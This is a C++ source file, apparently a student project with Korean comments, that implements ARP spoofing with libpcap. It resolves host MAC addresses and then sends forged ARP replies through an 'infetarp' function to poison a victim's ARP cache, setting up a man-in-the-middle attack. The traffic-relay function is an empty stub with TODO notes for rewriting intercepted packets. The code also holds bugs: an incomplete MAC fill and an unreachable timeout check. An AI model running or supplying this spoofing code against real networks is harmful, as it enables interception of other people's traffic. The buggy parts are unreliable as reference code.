#include "arp.h"
#include "mac_addr.h"

total_Arp Arp_Request(uint32_t sendip , uint32_t reip,char* name){
    total_Arp packet;
    makeuint8_tmac(packet.eth_he.sou,name);
    for(int i=0;i<6;i++)
        packet.eth_he.des[i] = 0xFF;
    packet.eth_he.type = htons(0x0806);
    packet.arp_he.hw_type = htons(0x0001);
    packet.arp_he.pro_type = htons(0x0800); 
    packet.arp_he.hw_len = 6;                     
    packet.arp_he.pro_len = 4;                    
    packet.arp_he.opcode = htons(0x0001);    //0x0001는 ARP 요청 패킷
    
    memcpy(packet.arp_he.sip, &sendip, 4);
    makeuint8_tmac(packet.arp_he.smac,name);

    for(int i=0;i<4;i++)
        packet.arp_he.tmac[i] = 0x00;
    memcpy(packet.arp_he.tip, &reip, 4);
    return packet;
}

void makeuint8_tmac(uint8_t* recv_mac, char* name){
    uint8_t* temp = make_my_mac(name);
    for(int i=0; i<6;i++)
        recv_mac[i] = temp[i];
}

//main에 있는 주석처럼 mac 주소를 받아오는 것을 구현해보려고 했는데 실패해서 GPT를 이용하여서 구현하였습니다.
//그래서 제가 이해하는 느낌으로 주석을 추가하겠습니다.
uint8_t* get_target_mac_by_arp(pcap_t* pcap, uint32_t target_ip, total_Arp packet) {
    if (pcap_sendpacket(pcap, reinterpret_cast<const u_char*>(&packet), sizeof(total_Arp)) != 0) {
        fprintf(stderr, "[!] ARP 요청 전송 실패: %s\n", pcap_geterr(pcap));
        return nullptr;
    }
    //pcap_sendpacket을 이용해 패킷을 보냅니다. 그 후 예외처리를 설정합니다.

    struct pcap_pkthdr* header;  //캡처된 패킷의 헤더 정보를 얻기 위해서 사용합니다. 시간 정보가 예시입니다. 
    const u_char* pkt;          //패킷 안에 어떤 데이터가 들어오는지 확인할 수 있도록 구조체를 설정해줍니다.
    int res;

    time_t start = time(nullptr); 
    while (true) {
        res = pcap_next_ex(pcap, &header, &pkt); //그 다음 패킷을 잡아보고 
        if (res == 0) continue; // timeout       //// res == 0: 패킷이 없어 타임 아웃이 나면 다음 루프로 계속 대기합니다.code 
        if (res == -1 || res == -2) break;      //-1, -2면 오류 대기이거나 루프 중단 요청이 나온 것 입니다.

        // Ethernet Type 검사
        if (ntohs(*(uint16_t*)(pkt + 12)) != 0x0806) continue; // ARP 패킷이 아니니까 다시 패킷을 받아온다.

        const u_char* arp_ptr = pkt + 14; //만약 arp 패키지면 pkt사이즈에 14를 추가 
        uint16_t opcode = ntohs(*(uint16_t*)(arp_ptr + 6)); //opcode도 확인하여 2중으로 확인합니다.
        if (opcode != 0x0002) continue; // ARP Reply 아님

        uint32_t sender_ip;
        memcpy(&sender_ip, arp_ptr + 14, 4); 
        if (sender_ip != target_ip) continue;

        // sender MAC 저장
        static uint8_t target_mac[6]; // 위의 조건들을 다 통과하면 내가 보낸 패킷이 맞으니까 target_mac으로 설정하여서 저장한다.
        memcpy(target_mac, arp_ptr + 8, 6); // 그리고 memcpy로 내가 설정한 return을 할 수 있는 값으로 설정.
        return target_mac; //그리고 내가 보낸 패킷으로 얻은 mac 값을 return 할 수 있도록 설정하였다.

        if (time(nullptr) - start > 5) break; // timeout: 5초
    }

    fprintf(stderr, "[!] ARP Reply를 받지 못했습니다.\n");
    return nullptr;
}


void Arp_Reply(pcap_t* pcap, uint8_t* s_mac, uint32_t sendip , uint32_t reip,char* name ){
    total_Arp packet;
    //for문을 이용해서 값을 넣는 것이 많은데 이것도 함수화를 해야하나?
    makeuint8_tmac(packet.eth_he.sou,name);
    for(int i=0;i<6;i++)
        packet.eth_he.des[i] = s_mac[i];
    
    packet.eth_he.type = htons(0x0806); //0x0806은 arp 패킷의 타입.
    packet.arp_he.hw_type = htons(0x0001); //0x001은 하드웨어 타입
    packet.arp_he.pro_type = htons(0x0800); 
    packet.arp_he.hw_len = 6;                     
    packet.arp_he.pro_len = 4;                    
    packet.arp_he.opcode = htons(0x0002);    //0x0002는 ARP 응답 요청

    memcpy(packet.arp_he.sip, &reip, 4);
    makeuint8_tmac(packet.arp_he.smac, name);

    for(int i=0;i<6;i++)
        packet.arp_he.tmac[i] = s_mac[i];
    memcpy(packet.arp_he.tip, &sendip, 4);

    pcap_sendpacket(pcap, reinterpret_cast<const u_char*>(&packet), sizeof(total_Arp));
}

void infetarp(pcap_t * pcap, uint8_t* s_mac, uint32_t sendip, uint32_t targetip, char *name){
    Arp_Reply(pcap, s_mac,sendip, targetip, name);
}

void makecollet(ip_collection* collete,int cnt, pcap_t * pcap, char** argv, char *name){
    total_Arp packet;
    uint8_t* know_mac;
    for(int i=0;i< (cnt-2)/2;i++){
        // 문자열을 바이너리 IP(uint32_t, 네트워크 바이트 오더)로 변환
        inet_pton(AF_INET, argv[2 + i*2], &collete[i].sendip);
        inet_pton(AF_INET, argv[3 + i*2], &collete[i].targetip);

        packet = Arp_Request(collete[i].sendip, collete[i].targetip, name);
        know_mac = get_target_mac_by_arp(pcap, collete[i].sendip, packet);
        memcpy(collete[i].sendmac, know_mac, 6);
        
        packet = Arp_Request(collete[i].targetip, collete[i].sendip, name);
        know_mac = get_target_mac_by_arp(pcap, collete[i].targetip, packet);
        memcpy(collete[i].targetmac, know_mac, 6);
    }
}

//arp spoof의 중심 함수 속였던 senderip가 target으로 보낸 패킷들을 내가 직접 보내주는 역할을 진행. 
//sendip가 보낸 패킷에 targetip가 찍혀있어야 보낼 거임.
//도착하고 나서 target으로 보내는 패킷은 나의 mac 주소 대신 target의 mac 주소를 사용.
void receiveandsend(pcap_t* pcap,ip_collection* collect){

}


//내일 와서 해야할것.
// get_my_addr에서 사용하는 엄청 긴 조건문을 따로 함수로 빼서
// receiveandsend에서 send에서 target으로 가는 ip인지 확인할 때 사용해야함.
// 그리고 내가 받은 패킷을 받고 나서 어떻게 고칠지도 생각해야함.
// 위의 경우에는 pkt를 받고 나서, ip, tcp, ICMP 등등 여러 패킷들을 생각해서 나의 MAC, IP 대신에 target의 것을 넣어야함.
